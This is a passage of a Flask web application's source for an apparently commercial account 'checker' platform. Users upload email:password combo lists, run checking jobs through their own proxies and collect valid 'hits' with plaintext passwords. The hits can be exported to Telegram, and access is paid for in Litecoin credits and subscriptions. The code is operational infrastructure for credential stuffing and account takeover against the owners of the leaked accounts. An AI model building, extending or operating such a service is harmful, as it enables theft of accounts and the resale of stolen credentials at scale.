    LTC_WATCHER_RUNNING = True
    while True:
        try:
            with db() as c:
                orders = [dict(r) for r in c.execute("SELECT * FROM shop_orders WHERE status='pending' ORDER BY id ASC LIMIT 50").fetchall()]
            for o in orders:
                try:
                    try:
                        created = datetime.fromisoformat(o["created_at"])
                        if (datetime.utcnow() - created).total_seconds() > SHOP_ORDER_TTL_MIN * 60:
                            cancel_order(o["id"]); continue
                    except Exception: pass
                    tx = check_ltc_tx(o["ltc_address"], float(o["ltc_amount"]), o["created_at"])
                    if tx: mark_order_paid(o["id"], tx["hash"])
                except Exception: pass
            with db() as c:
                subs = [dict(r) for r in c.execute("SELECT * FROM subscriptions WHERE status='pending_payment' LIMIT 30").fetchall()]
            for s in subs:
                try:
                    tx = check_ltc_tx(s["ltc_address"], float(s["price_ltc"]), s["created_at"])
                    if tx: activate_subscription(s["id"], tx["hash"])
                except Exception: pass
        except Exception: pass
        try:
            if random.randint(1, 100) == 1: cleanup_old_sessions(30)
        except Exception: pass
        time.sleep(LTC_WATCHER_INTERVAL)

def start_ltc_watcher():
    global LTC_WATCHER_RUNNING
    if LTC_WATCHER_RUNNING: return
    threading.Thread(target=ltc_watcher_loop, daemon=True).start()

def backup_worker():
    os.makedirs(BACKUP_DIR, exist_ok=True)
    while True:
        try:
            ts = datetime.utcnow().strftime("%Y%m%d_%H%M%S")
            out = os.path.join(BACKUP_DIR, f"checker_{ts}.db")
            src = sqlite3.connect(DB_PATH, timeout=30); dst = sqlite3.connect(out)
            try:
                with dst: src.backup(dst)
            finally: dst.close(); src.close()
            files = sorted(f for f in os.listdir(BACKUP_DIR) if f.startswith("checker_") and f.endswith(".db"))
            while len(files) > BACKUP_KEEP:
                old = files.pop(0)
                try: os.remove(os.path.join(BACKUP_DIR, old))
                except Exception: pass
        except Exception: pass
        time.sleep(BACKUP_INTERVAL_SEC)

def start_backup_worker():
    threading.Thread(target=backup_worker, daemon=True).start()

# ===================== FLASK =====================
app = Flask(__name__, static_folder="static", static_url_path="/static")
app.secret_key = SECRET_KEY
app.permanent_session_lifetime = timedelta(days=90)

@app.before_request
def _start_timer(): request._start_time = time.time()

@app.after_request
def _log_slow(response):
    try:
        dur = time.time() - getattr(request, "_start_time", time.time())
        if dur > 3.0: print(f"[slow] {request.method} {request.path} · {dur:.2f}s")
    except Exception: pass
    return response

_online_count_cache = {"value": 0, "ts": 0.0}
_chart_cache = {"data": None, "ts": 0.0}

def current_user():
    tg_id = session.get("tg_id")
    if not tg_id: return None
    return get_user_by_tg(int(tg_id))

def login_required(f):
    @wraps(f)
    def w(*a, **k):
        u = current_user()
        if not u: return redirect(url_for("login"))
        if u.get("banned"): session.clear(); return redirect(url_for("login"))
        sid = session.get("sid")
        if sid: touch_session(sid, u["id"], u["tg_id"], request.remote_addr, request.headers.get("User-Agent"))
        return f(*a, **k)
    return w

def staff_required(f):
    @wraps(f)
    def w(*a, **k):
        u = current_user()
        if not u or u.get("role") not in ("owner", "admin"):
            return jsonify({"ok": False, "error": "Keine Berechtigung"}), 403
        return f(*a, **k)
    return w

def owner_required(f):
    @wraps(f)
    def w(*a, **k):
        u = current_user()
        if not u or u.get("role") != "owner":
            return jsonify({"ok": False, "error": "Nur Owner"}), 403
        return f(*a, **k)
    return w

@app.route("/health")
def health():
    try:
        with db() as c: c.execute("SELECT 1").fetchone()
        return "ok", 200
    except Exception as e: return f"db error: {e}", 500

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None; step = "id"; tg_id_val = ""
    if request.method == "POST":
        action = request.form.get("action", "request")
        try: tg_id = int(request.form.get("tg_id", "0"))
        except ValueError: tg_id = 0
        tg_id_val = str(tg_id) if tg_id else ""
        if action == "back": step = "id"
        elif action == "request" and tg_id == OWNER_TG_ID: step = "owner_pw"
        elif action == "owner_verify":
            pw = request.form.get("password", "")
            if tg_id != OWNER_TG_ID: error = "Falsche ID"; step = "id"
            elif not owner_password_is_set(): error = "Owner-Passwort nicht gesetzt"; step = "id"
            elif not verify_owner_password(pw): error = "Falsches Passwort"; step = "owner_pw"
            else:
                u = get_or_create_user(tg_id)
                if u.get("banned"): error = "Account gesperrt"; step = "id"
                else:
                    session["tg_id"] = tg_id; session["sid"] = secrets.token_hex(16)
                    session["owner_auth"] = True; session.permanent = True
                    touch_session(session["sid"], u["id"], tg_id, request.remote_addr, request.headers.get("User-Agent"))
                    return redirect(url_for("dashboard"))
        elif action == "request":
            if not tg_id: error = "Ungültige Telegram ID"
            else:
                u = get_or_create_user(tg_id)
                if u.get("banned"): error = "Account gesperrt"
                else:
                    ok, res = create_login_code(tg_id)
                    if not ok: error = res; step = "id"
                    else:
                        sent, msg = send_login_code(tg_id, res)
                        if not sent: error = f"Code erstellt, aber senden fehlgeschlagen: {msg}"; step = "id"
                        else: step = "code"
        elif action == "verify":
            code = request.form.get("code", "").strip()
            if tg_id == OWNER_TG_ID: step = "owner_pw"; error = "Owner nutzt Passwort-Login"
            else:
                ok, msg = verify_login_code(tg_id, code)
                if ok:
                    u = get_user_by_tg(tg_id)
                    if not u or u.get("banned"): error = "Account gesperrt"; step = "id"
                    else:
                        session["tg_id"] = tg_id; session["sid"] = secrets.token_hex(16)
                        session.pop("owner_auth", None); session.permanent = True
                        touch_session(session["sid"], u["id"], tg_id, request.remote_addr, request.headers.get("User-Agent"))
                        return redirect(url_for("dashboard"))
                else: error = msg; step = "code"
    bot_username = get_login_bot_username()
    return render_template_string(LOGIN_HTML, error=error, step=step, tg_id=tg_id_val, bot_username=bot_username)

@app.route("/logout")
def logout(): session.clear(); return redirect(url_for("login"))

@app.route("/")
@login_required
def dashboard(): return render_template_string(DASHBOARD_HTML)

@app.route("/api/me")
@login_required
def api_me():
    u = current_user()
    return jsonify({"ok": True, "user": {
        "id": u["id"], "tg_id": u["tg_id"], "username": u["username"],
        "display_name": u["display_name"], "role": u["role"],
        "balance": float(u["balance"] or 0), "banned": u["banned"],
        "has_bot": bool(user_bot_token(u)),
    }})

@app.route("/api/me/summary")
@login_required
def api_me_summary():
    u = current_user()
    jobs = get_user_jobs(u["id"], 15)
    running = sum(1 for j in jobs if j["status"] == "running")
    stats = platform_stats() if u.get("role") in ("owner", "admin") else None
    return jsonify({"ok": True, "balance": float(u["balance"] or 0), "hits": u["total_hits"] or 0,
                    "jobs": u["total_checks"] or 0, "running": running, "recent_jobs": jobs, "stats": stats})

@app.route("/api/online/count")
@login_required
def api_online_count():
    now = time.time()
    if now - _online_count_cache["ts"] < 5: return jsonify({"ok": True, "count": _online_count_cache["value"]})
    cutoff = (datetime.utcnow() - timedelta(seconds=ONLINE_WINDOW_SEC)).isoformat()
    with db() as c:
        n = c.execute("SELECT COUNT(DISTINCT user_id) c FROM sessions_track WHERE last_ping>=?", (cutoff,)).fetchone()["c"]
    _online_count_cache["value"] = n; _online_count_cache["ts"] = now
    return jsonify({"ok": True, "count": n})

@app.route("/api/stats/chart")
@login_required
def api_stats_chart():
    now = time.time()
    if _chart_cache["data"] is not None and now - _chart_cache["ts"] < 60:
        return jsonify({"ok": True, "data": _chart_cache["data"]})
    out = []
    with db() as c:
        for i in range(6, -1, -1):
            day = (datetime.utcnow() - timedelta(days=i)).date()
            start = datetime(day.year, day.month, day.day).isoformat()
            end = (datetime(day.year, day.month, day.day) + timedelta(days=1)).isoformat()
            n = c.execute("SELECT COUNT(*) c FROM hits WHERE created_at>=? AND created_at<?", (start, end)).fetchone()["c"]
            out.append({"label": day.strftime("%d.%m"), "count": n})
    _chart_cache["data"] = out; _chart_cache["ts"] = now
    return jsonify({"ok": True, "data": out})

@app.route("/api/stats/full")
@staff_required
def api_stats_full():
    with db() as c:
        jobs_total = c.execute("SELECT COUNT(*) c FROM jobs").fetchone()["c"]
        jobs_done = c.execute("SELECT COUNT(*) c FROM jobs WHERE status='done'").fetchone()["c"]
        jobs_running = c.execute("SELECT COUNT(*) c FROM jobs WHERE status='running'").fetchone()["c"]
        today = (datetime.utcnow() - timedelta(days=1)).isoformat()
        hits_today = c.execute("SELECT COUNT(*) c FROM hits WHERE created_at>=?", (today,)).fetchone()["c"]
        by_mode = {}
        for r in c.execute("SELECT mode, COUNT(*) c FROM jobs GROUP BY mode").fetchall(): by_mode[r["mode"]] = r["c"]
        top_users = [dict(r) for r in c.execute("""
            SELECT u.id, u.tg_id, u.username, u.display_name, u.role, u.balance,
                   (SELECT COUNT(*) FROM jobs j WHERE j.user_id=u.id) AS jobs_count,
                   (SELECT COUNT(*) FROM hits h WHERE h.user_id=u.id) AS hits_count
            FROM users u ORDER BY hits_count DESC LIMIT 10""").fetchall()]
    return jsonify({"ok": True, "jobs_total": jobs_total, "jobs_done": jobs_done,
                    "jobs_running": jobs_running, "hits_today": hits_today,
                    "by_mode": by_mode, "top_users": top_users})

@app.route("/api/my/bot/info")
@login_required
def api_my_bot_info():
    u = current_user(); token = user_bot_token(u)
    if not token: return jsonify({"ok": True, "configured": False, "bot": None})
    masked = token[:8] + "…" + token[-6:] if len(token) > 20 else "…"
    info = tg_get_me(token)
    return jsonify({"ok": True, "configured": True, "masked": masked,
                    "bot": (info or {}).get("result") if info else None,
                    "valid": bool(info and info.get("ok"))})

@app.route("/api/my/bot/set", methods=["POST"])
@login_required
def api_my_bot_set():
    u = current_user(); data = request.get_json(silent=True) or {}
    token = (data.get("token") or "").strip()
    if not token: return jsonify({"ok": False, "error": "Token leer"}), 400
    if ":" not in token or len(token) < 20: return jsonify({"ok": False, "error": "Token-Format ungültig"}), 400
    info = tg_get_me(token)
    if not (info and info.get("ok")):
        return jsonify({"ok": False, "error": "Token ungültig", "detail": (info or {}).get("description")}), 400
    with db() as c: c.execute("UPDATE users SET bot_token=? WHERE id=?", (token, u["id"]))
    try: start_bot_worker_for(token)
    except Exception: pass
    return jsonify({"ok": True, "bot": info.get("result")})

@app.route("/api/my/bot/clear", methods=["POST"])
@login_required
def api_my_bot_clear():
    u = current_user()
    with db() as c: c.execute("UPDATE users SET bot_token='' WHERE id=?", (u["id"],))
    return jsonify({"ok": True})

@app.route("/api/my/bot/test", methods=["POST"])
@login_required
def api_my_bot_test():
    u = current_user(); token = user_bot_token(u)
    if not token: return jsonify({"ok": False, "error": "Kein Token gesetzt"}), 400
    r = tg_send_message(token, u["tg_id"], "🧪 Test-Nachricht von Checker Platform")
    if r and r.get("ok"): return jsonify({"ok": True})
    return jsonify({"ok": False, "error": (r or {}).get("description", "Fehler")}), 500

@app.route("/api/my/proxies")
@login_required
def api_my_proxies():
    u = current_user(); proxies = get_user_proxies(u["id"], only_enabled=False); safe = []
    for p in proxies:
        raw = p.get("proxy") or ""; parts = raw.split(":"); masked = raw
        if len(parts) == 4: masked = f"{parts[0]}:{parts[1]}:***:***"
        elif "@" in raw:
            _, hostport = raw.rsplit("@", 1); masked = f"***@{hostport}"
        safe.append({"id": p["id"], "masked": masked, "enabled": p["enabled"],
                     "fail_count": p["fail_count"], "last_used": p.get("last_used"),
                     "created_at": p.get("created_at")})
    return jsonify({"ok": True, "proxies": safe, "global_enabled": proxy_enabled_globally()})

@app.route("/api/my/proxies/add", methods=["POST"])
@login_required
def api_my_proxies_add():
    u = current_user(); data = request.get_json(silent=True) or {}
    raw = (data.get("proxies") or "").strip()
    if not raw: return jsonify({"ok": False, "error": "Keine proxies"}), 400
    lines = [l.strip() for l in raw.splitlines() if l.strip()]
    added, invalid = 0, 0
    with db() as c:
        for line in lines[:200]:
            p = parse_proxy_string(line)
            if not p: invalid += 1; continue
            c.execute("INSERT INTO user_proxies(user_id,proxy,enabled,created_at) VALUES(?,?,?,?)",
                      (u["id"], line, 1, datetime.utcnow().isoformat()))
            added += 1
    return jsonify({"ok": True, "added": added, "invalid": invalid})

@app.route("/api/my/proxies/toggle", methods=["POST"])
@login_required
def api_my_proxies_toggle():
    u = current_user(); data = request.get_json(silent=True) or {}
    try: pid = int(data.get("id") or 0); enabled = 1 if data.get("enabled") else 0
    except Exception: return jsonify({"ok": False, "error": "Ungültig"}), 400
    with db() as c: c.execute("UPDATE user_proxies SET enabled=? WHERE id=? AND user_id=?", (enabled, pid, u["id"]))
    return jsonify({"ok": True})

@app.route("/api/my/proxies/clear", methods=["POST"])
@login_required
def api_my_proxies_clear():
    u = current_user()
    with db() as c: c.execute("DELETE FROM user_proxies WHERE user_id=?", (u["id"],))
    return jsonify({"ok": True})

@app.route("/api/my/start", methods=["POST"])
@login_required
def api_my_start():
    u = current_user(); mode = request.form.get("mode", MODE_PAYBACK)
    if mode not in ALL_MODES: return jsonify({"ok": False, "error": "Ungültiger Mode"}), 400
    f = request.files.get("file")
    if not f: return jsonify({"ok": False, "error": "Keine Datei"}), 400
    try: f.seek(0, 2); size = f.tell(); f.seek(0)
    except Exception: size = None
    if size is not None and size > MAX_FILE_SIZE_BYTES:
        return jsonify({"ok": False, "error": f"Datei zu groß. Maximal 500 MB."}), 400
    accounts = []; line_count = 0
    try:
        raw = f.read(MAX_FILE_SIZE_BYTES + 1)
        if len(raw) > MAX_FILE_SIZE_BYTES: return jsonify({"ok": False, "error": "Datei zu groß"}), 400
        text = raw.decode("utf-8", errors="ignore")
    except Exception as e: return jsonify({"ok": False, "error": f"Datei-Lesefehler: {e}"}), 400
    for line in text.splitlines():
        line_count += 1
        if line_count > MAX_ACCOUNTS_PER_JOB: return jsonify({"ok": False, "error": "Zu viele Accounts"}), 400
        line = line.strip()
        if not line or ":" not in line: continue
        e, p = line.split(":", 1)
        if e and p: accounts.append((e.strip(), p.strip()))
    if not accounts: return jsonify({"ok": False, "error": "Keine gültigen Accounts"}), 400
    if len(accounts) > MAX_ACCOUNTS_PER_JOB: return jsonify({"ok": False, "error": "Zu viele Accounts"}), 400
    ok, res = start_job_for_user(u, mode, accounts)
    if not ok: return jsonify({"ok": False, "error": res}), 400
    return jsonify({"ok": True, "job_id": res, "count": len(accounts),
                    "cost": 0 if u.get("role") == "owner" else max(1, (len(accounts) + 999) // 1000 * CREDITS_PER_1000)})

@app.route("/api/job/<int:jid>")
@login_required
def api_job(jid):
    u = current_user(); j = get_job(jid)
    if not j or (j["user_id"] != u["id"] and u.get("role") not in ("owner", "admin")):
        return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    return jsonify({"ok": True, "job": j})

@app.route("/api/job/<int:jid>/stop", methods=["POST"])
@login_required
def api_job_stop(jid):
    u = current_user(); j = get_job(jid)
    if not j or (j["user_id"] != u["id"] and u.get("role") not in ("owner", "admin")):
        return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    set_job_stop(jid); update_job(jid, status="stopped", finished_at=datetime.utcnow().isoformat())
    return jsonify({"ok": True, "stopped": True, "job_id": jid})

@app.route("/api/job/<int:jid>/send_telegram", methods=["POST"])
@login_required
def api_job_send_telegram(jid):
    u = current_user(); j = get_job(jid)
    if not j or (j["user_id"] != u["id"] and u.get("role") not in ("owner", "admin")):
        return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    ok, msg = send_hits_to_telegram(jid, u if j["user_id"] == u["id"] else None)
    return jsonify({"ok": ok, "message": msg})

@app.route("/api/my/jobs")
@login_required
def api_my_jobs():
    u = current_user(); return jsonify({"ok": True, "jobs": get_user_jobs(u["id"], 50)})

@app.route("/api/my/hits")
@login_required
def api_my_hits():
    u = current_user(); mode = request.args.get("mode") or None
    hits = get_user_hits(u["id"], 2000)
    if mode: hits = [h for h in hits if h["mode"] == mode]
    return jsonify({"ok": True, "hits": hits})

@app.route("/api/my/hits/send_telegram", methods=["POST"])
@login_required
def api_my_hits_send_telegram():
    u = current_user(); token = user_bot_token(u)
    if not token: return jsonify({"ok": False, "message": "Kein Bot-Token"}), 400
    hits = get_user_hits(u["id"], 5000)
    if not hits: return jsonify({"ok": False, "message": "Keine Hits"}), 400
    lines = ["=== ALL HITS EXPORT ===", "User: %s" % u["tg_id"], "Total: %d" % len(hits), ""]
    for i, h in enumerate(hits, 1):
        lines.append("#%d | %s | %s" % (i, h["mode"], h["email"]))
        lines.append("    pass: %s" % h["password"])
        lines.append("    extra: %s" % json.dumps(h.get("extra") or {}, ensure_ascii=False))
        lines.append("")
    content = "\n".join(lines).encode("utf-8")
    fname = "all_hits_%s_%s.txt" % (u["tg_id"], datetime.utcnow().strftime("%Y%m%d_%H%M%S"))
    r = tg_send_document(token, u["tg_id"], fname, content, "📦 Alle Hits · %d" % len(hits))
    if r and r.get("ok"): return jsonify({"ok": True, "message": "Gesendet"})
    return jsonify({"ok": False, "message": (r or {}).get("description", "Fehler")}), 500

@app.route("/api/my/credits")
@login_required
def api_my_credits():
    u = current_user()
    return jsonify({"ok": True, "balance": float(u["balance"] or 0), "spent": float(u["total_spent"] or 0),
                    "transactions": get_transactions(u["id"], 50)})

@app.route("/api/ltc/rate")
@login_required
def api_ltc_rate():
    return jsonify({"ok": True, "rate": LTC_RATE_LIVE["value"], "source": LTC_RATE_LIVE["source"],
                    "connected": LTC_RATE_LIVE["connected"], "age_sec": round(time.time() - LTC_RATE_LIVE["ts"], 1)})

@app.route("/api/shop/packages")
@login_required
def api_shop_packages():
    packs = []
    for p in SHOP_PACKAGES:
        base = float(p["eur"]); final, pct = calc_discounted_eur(p["id"], base)
        packs.append({"id": p["id"], "label": p["label"], "credits": p["credits"],
                      "eur": final, "eur_base": base, "discount": pct, "ltc": eur_to_ltc(final)})
    return jsonify({"ok": True, "packages": packs, "ltc_rate": get_ltc_eur_rate(),
                    "ltc_address": LTC_ADDRESS, "ttl_min": SHOP_ORDER_TTL_MIN})

@app.route("/api/shop/buy", methods=["POST"])
@login_required
def api_shop_buy():
    u = current_user(); data = request.get_json(silent=True) or {}
    pkg_id = (data.get("package_id") or "").strip()
    if pkg_id not in [p["id"] for p in SHOP_PACKAGES]: return jsonify({"ok": False, "error": "Unbekanntes Paket"}), 400
    oid = create_shop_order(u["id"], u["tg_id"], pkg_id)
    if not oid: return jsonify({"ok": False, "error": "Bestellung fehlgeschlagen"}), 500
    return jsonify({"ok": True, "order_id": oid})

@app.route("/api/shop/order/<int:oid>")
@login_required
def api_shop_order(oid):
    u = current_user(); o = get_shop_order(oid)
    if not o or (o["user_id"] != u["id"] and u.get("role") not in ("owner", "admin")):
        return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    return jsonify({"ok": True, "order": o})

@app.route("/api/shop/my")
@login_required
def api_shop_my():
    u = current_user(); return jsonify({"ok": True, "orders": get_user_shop_orders(u["id"], 50)})

@app.route("/api/shop/order/<int:oid>/check", methods=["POST"])
@login_required
def api_shop_check(oid):
    u = current_user(); o = get_shop_order(oid)
    if not o or o["user_id"] != u["id"]: return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    if o["status"] == "paid": return jsonify({"ok": True, "paid": True, "message": "Status: paid"})
    tx = check_ltc_tx(o["ltc_address"], float(o["ltc_amount"]), o["created_at"])
    if tx:
        if o["status"] == "cancelled": revive_cancelled_order(oid, tx["hash"])
        else: mark_order_paid(oid, tx["hash"])
        return jsonify({"ok": True, "paid": True, "tx": tx["hash"]})
    return jsonify({"ok": True, "paid": False, "message": "Noch keine passende Transaktion"})

@app.route("/api/shop/order/<int:oid>/cancel", methods=["POST"])
@login_required
def api_shop_cancel(oid):
    u = current_user(); o = get_shop_order(oid)
    if not o or o["user_id"] != u["id"]: return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    cancel_order(oid); return jsonify({"ok": True})

@app.route("/api/subscriptions/plans")
@login_required
def api_sub_plans():
    plans = list_subscription_plans(); rate = get_ltc_eur_rate()
    out = []
    for p in plans:
        out.append({"id": p["id"], "label": p["label"], "credits_per_month": p["credits_per_month"],
                    "price_eur": p["price_eur"], "price_ltc": round(p["price_eur"] / rate, 8) if rate > 0 else 0,
                    "description": p["description"], "priority": p["priority"]})
    return jsonify({"ok": True, "plans": out, "ltc_rate": rate, "ltc_address": LTC_ADDRESS})

@app.route("/api/subscriptions/start", methods=["POST"])
@login_required
def api_sub_start():
    u = current_user(); data = request.get_json(silent=True) or {}
    plan_id = (data.get("plan_id") or "").strip()
    if not plan_id: return jsonify({"ok": False, "error": "Kein Plan"}), 400
    sub_id = create_subscription(u["id"], u["tg_id"], plan_id)
    if not sub_id: return jsonify({"ok": False, "error": "Plan ungültig"}), 400
    return jsonify({"ok": True, "sub_id": sub_id})

@app.route("/api/subscriptions/mine")
@login_required
def api_sub_mine():
    u = current_user()
    with db() as c:
        subs = [dict(r) for r in c.execute("SELECT * FROM subscriptions WHERE user_id=? ORDER BY id DESC LIMIT 20", (u["id"],)).fetchall()]
    return jsonify({"ok": True, "subscriptions": subs, "has_active": user_has_active_subscription(u["id"]),
                    "priority": user_priority(u["id"])})

@app.route("/api/subscriptions/<int:sub_id>")
@login_required
def api_sub_get(sub_id):
    u = current_user()
    with db() as c:
        r = c.execute("SELECT * FROM subscriptions WHERE id=?", (sub_id,)).fetchone()
        s = dict(r) if r else None
    if not s or (s["user_id"] != u["id"] and u.get("role") not in ("owner", "admin")):
        return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    return jsonify({"ok": True, "subscription": s})

@app.route("/api/subscriptions/<int:sub_id>/check", methods=["POST"])
@login_required
def api_sub_check(sub_id):
    u = current_user()
    with db() as c:
        r = c.execute("SELECT * FROM subscriptions WHERE id=?", (sub_id,)).fetchone()
        s = dict(r) if r else None
    if not s or s["user_id"] != u["id"]: return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    if s["status"] == "active": return jsonify({"ok": True, "active": True})
    tx = check_ltc_tx(s["ltc_address"], float(s["price_ltc"]), s["created_at"])
    if tx: activate_subscription(sub_id, tx["hash"]); return jsonify({"ok": True, "active": True, "tx": tx["hash"]})
    return jsonify({"ok": True, "active": False, "message": "Zahlung noch nicht erkannt"})

@app.route("/api/subscriptions/<int:sub_id>/cancel", methods=["POST"])
@login_required
def api_sub_cancel(sub_id):
    u = current_user()
    with db() as c:
        r = c.execute("SELECT * FROM subscriptions WHERE id=?", (sub_id,)).fetchone()
        s = dict(r) if r else None
    if not s or s["user_id"] != u["id"]: return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    cancel_subscription(sub_id); return jsonify({"ok": True})

@app.route("/api/admin/subscriptions")
@staff_required
def api_admin_subs():
    with db() as c:
        return jsonify({"ok": True, "subscriptions": [dict(r) for r in c.execute(
            """SELECT s.*, u.tg_id, u.username, u.display_name FROM subscriptions s
               LEFT JOIN users u ON u.id=s.user_id ORDER BY s.id DESC LIMIT 200""").fetchall()]})

@app.route("/api/admin/subscriptions/<int:sub_id>/activate", methods=["POST"])
@staff_required
def api_admin_sub_activate(sub_id): return jsonify({"ok": activate_subscription(sub_id, "manual")})

@app.route("/api/admin/online")
@staff_required
def api_admin_online(): return jsonify({"ok": True, "sessions": get_online_users(), "known": get_known_users_overview(200)})

@app.route("/api/admin/users")
@staff_required
def api_admin_users(): return jsonify({"ok": True, "users": list_users(200)})

@app.route("/api/admin/gift", methods=["POST"])
@staff_required
def api_admin_gift():
    me = current_user(); data = request.get_json(silent=True) or {}
    try: tg_id = int(data.get("tg_id") or 0); amt = float(data.get("amount") or 0)
    except (ValueError, TypeError): return jsonify({"ok": False, "error": "Ungültige Werte"}), 400
    if not tg_id or not amt: return jsonify({"ok": False, "error": "tg_id und amount nötig"}), 400
    target = get_user_by_tg(tg_id)
    if not target: return jsonify({"ok": False, "error": "User nicht gefunden"}), 404
    nb = adjust_balance(target["id"], amt, "admin_gift", data.get("note") or "", me["id"])
    return jsonify({"ok": True, "balance": nb})

@app.route("/api/admin/role", methods=["POST"])
@owner_required
def api_admin_role():
    data = request.get_json(silent=True) or {}
    try: tg_id = int(data.get("tg_id") or 0)
    except (ValueError, TypeError): return jsonify({"ok": False, "error": "Ungültige TG-ID"}), 400
    role = data.get("role") or "user"
    if role not in ("user", "admin", "owner"): return jsonify({"ok": False, "error": "Ungültige Rolle"}), 400
    if role == "owner" and tg_id != OWNER_TG_ID: return jsonify({"ok": False, "error": "Nur ein Owner"}), 400
    with db() as c: c.execute("UPDATE users SET role=? WHERE tg_id=?", (role, tg_id))
    return jsonify({"ok": True})

@app.route("/api/admin/ban", methods=["POST"])
@staff_required
def api_admin_ban():
    data = request.get_json(silent=True) or {}
    try: tg_id = int(data.get("tg_id") or 0); banned = 1 if data.get("banned") else 0
    except (ValueError, TypeError): return jsonify({"ok": False, "error": "Ungültig"}), 400
    with db() as c: c.execute("UPDATE users SET banned=? WHERE tg_id=?", (banned, tg_id))
    return jsonify({"ok": True})

@app.route("/api/admin/alljobs")
@staff_required
def api_admin_alljobs():
    with db() as c:
        return jsonify({"ok": True, "jobs": [dict(r) for r in c.execute(
            """SELECT j.*, u.tg_id, u.username, u.display_name FROM jobs j
               LEFT JOIN users u ON u.id=j.user_id ORDER BY j.id DESC LIMIT 200""").fetchall()]})

@app.route("/api/admin/log")
@staff_required
def api_admin_log(): return jsonify({"ok": True, "log": get_activity(200)})

@app.route("/api/admin/shop/orders")
@staff_required
def api_admin_shop_orders():
    return jsonify({"ok": True, "orders": get_all_shop_orders(200, request.args.get("status") or None)})

@app.route("/api/admin/shop/order/<int:oid>/mark", methods=["POST"])
@staff_required
def api_admin_shop_mark(oid):
    me = current_user(); data = request.get_json(silent=True) or {}
    ok = mark_order_paid(oid, data.get("tx_hash") or "", me["id"])
    return jsonify({"ok": ok})

@app.route("/api/admin/shop_discounts")
@owner_required
def api_admin_shop_discounts_get():
    return jsonify({"ok": True, "discounts": get_shop_discounts(),
                    "packages": [{"id": p["id"], "label": p["label"], "credits": p["credits"], "eur": p["eur"]} for p in SHOP_PACKAGES]})

@app.route("/api/admin/shop_discounts", methods=["POST"])
@owner_required
def api_admin_shop_discounts_set():
    data = request.get_json(silent=True) or {}
    set_shop_discounts(data.get("discounts") or {}); return jsonify({"ok": True})

@app.route("/api/admin/settings")
@owner_required
def api_admin_settings():
    return jsonify({"ok": True, "settings": {
        "owner_tg": OWNER_TG_ID, "online_window": ONLINE_WINDOW_SEC,
        "credits_per_1000": CREDITS_PER_1000, "threads": THREADS,
        "ltc_address": LTC_ADDRESS, "ltc_rate": get_ltc_eur_rate(),
        "ltc_watcher_interval": LTC_WATCHER_INTERVAL,
        "shop_order_ttl_min": SHOP_ORDER_TTL_MIN, "proxy_enabled": proxy_enabled_globally()}})

@app.route("/api/admin/proxy_toggle", methods=["POST"])
@owner_required
def api_admin_proxy_toggle():
    data = request.get_json(silent=True) or {}
    enabled = "1" if data.get("enabled") else "0"; set_setting("proxy_enabled", enabled)
    return jsonify({"ok": True, "enabled": enabled == "1"})

@app.route("/api/admin/ping_settings")
@owner_required
def api_admin_ping_settings_get():
    return jsonify({"ok": True, "settings": {
        "ping_owner_on_sale": get_setting("ping_owner_on_sale", "1") == "1",
        "ping_user_on_sale": get_setting("ping_user_on_sale", "1") == "1"}})

@app.route("/api/admin/ping_settings", methods=["POST"])
@owner_required
def api_admin_ping_settings_set():
    data = request.get_json(silent=True) or {}
    for k in ("ping_owner_on_sale", "ping_user_on_sale"):
        if k in data: set_setting(k, "1" if data[k] else "0")
    return jsonify({"ok": True})

@app.route("/api/admin/login_bot/info")
@owner_required
def api_admin_login_bot_info():
    tok = get_login_bot_token()
    if not tok: return jsonify({"ok": True, "configured": False, "bot": None})
    masked = tok[:8] + "…" + tok[-6:] if len(tok) > 20 else "…"
    info = tg_get_me(tok)
    return jsonify({"ok": True, "configured": True, "masked": masked,
                    "bot": (info or {}).get("result") if info else None,
                    "valid": bool(info and info.get("ok"))})

@app.route("/api/admin/login_bot/set", methods=["POST"])
@owner_required
def api_admin_login_bot_set():
    data = request.get_json(silent=True) or {}
    token = (data.get("token") or "").strip()
    if not token: return jsonify({"ok": False, "error": "Token leer"}), 400
    if ":" not in token or len(token) < 20: return jsonify({"ok": False, "error": "Token-Format ungültig"}), 400
    info = tg_get_me(token)
    if not (info and info.get("ok")):
        return jsonify({"ok": False, "error": "Token ungültig", "detail": (info or {}).get("description")}), 400
    set_setting("login_bot_token", token)
    uname = (info.get("result") or {}).get("username") or ""
    if uname: set_setting("login_bot_username", uname)
    try: start_bot_worker_for(token)
    except Exception: pass
    return jsonify({"ok": True, "bot": info.get("result")})

@app.route("/api/admin/login_bot/test", methods=["POST"])
@owner_required
def api_admin_login_bot_test():
    u = current_user(); tok = get_login_bot_token()
    if not tok: return jsonify({"ok": False, "error": "Kein Token gesetzt"}), 400
    r = tg_send_message(tok, u["tg_id"], "🔐 Test: Login-Bot funktioniert!")
    if r and r.get("ok"): return jsonify({"ok": True})
    return jsonify({"ok": False, "error": (r or {}).get("description", "Fehler")}), 500

@app.route("/api/admin/owner_password/status")
@owner_required
def api_admin_owner_pw_status(): return jsonify({"ok": True, "set": owner_password_is_set()})

@app.route("/api/admin/owner_password", methods=["POST"])
@owner_required
def api_admin_owner_pw_set():
    data = request.get_json(silent=True) or {}
    old = data.get("old") or ""; new = data.get("new") or ""
    if not new or len(new) < 6: return jsonify({"ok": False, "error": "Neues Passwort zu kurz"}), 400
    if owner_password_is_set() and not verify_owner_password(old):
        return jsonify({"ok": False, "error": "Aktuelles Passwort falsch"}), 400
    set_owner_password(new); return jsonify({"ok": True})


# ===================== API ROUTES (v20) =====================

@app.route("/api/v1/keys", methods=["GET"])
@login_required
def api_v1_list_keys():
    u = current_user()
    return jsonify({"ok": True, "keys": list_api_keys(u["id"])})

@app.route("/api/v1/keys", methods=["POST"])
@login_required
def api_v1_create_key():
    u = current_user()
    data = request.get_json(silent=True) or {}
    label = (data.get("label") or "")[:64]
    try:
        rl = int(data.get("rate_limit_per_min") or 60)
        rl = max(1, min(1000, rl))
    except Exception:
        rl = 60
    key = create_api_key(u["id"], label, rl)
    log_activity(u["id"], u["tg_id"], "api_key_created", "label=%s" % label)
    return jsonify({"ok": True, "key": key})

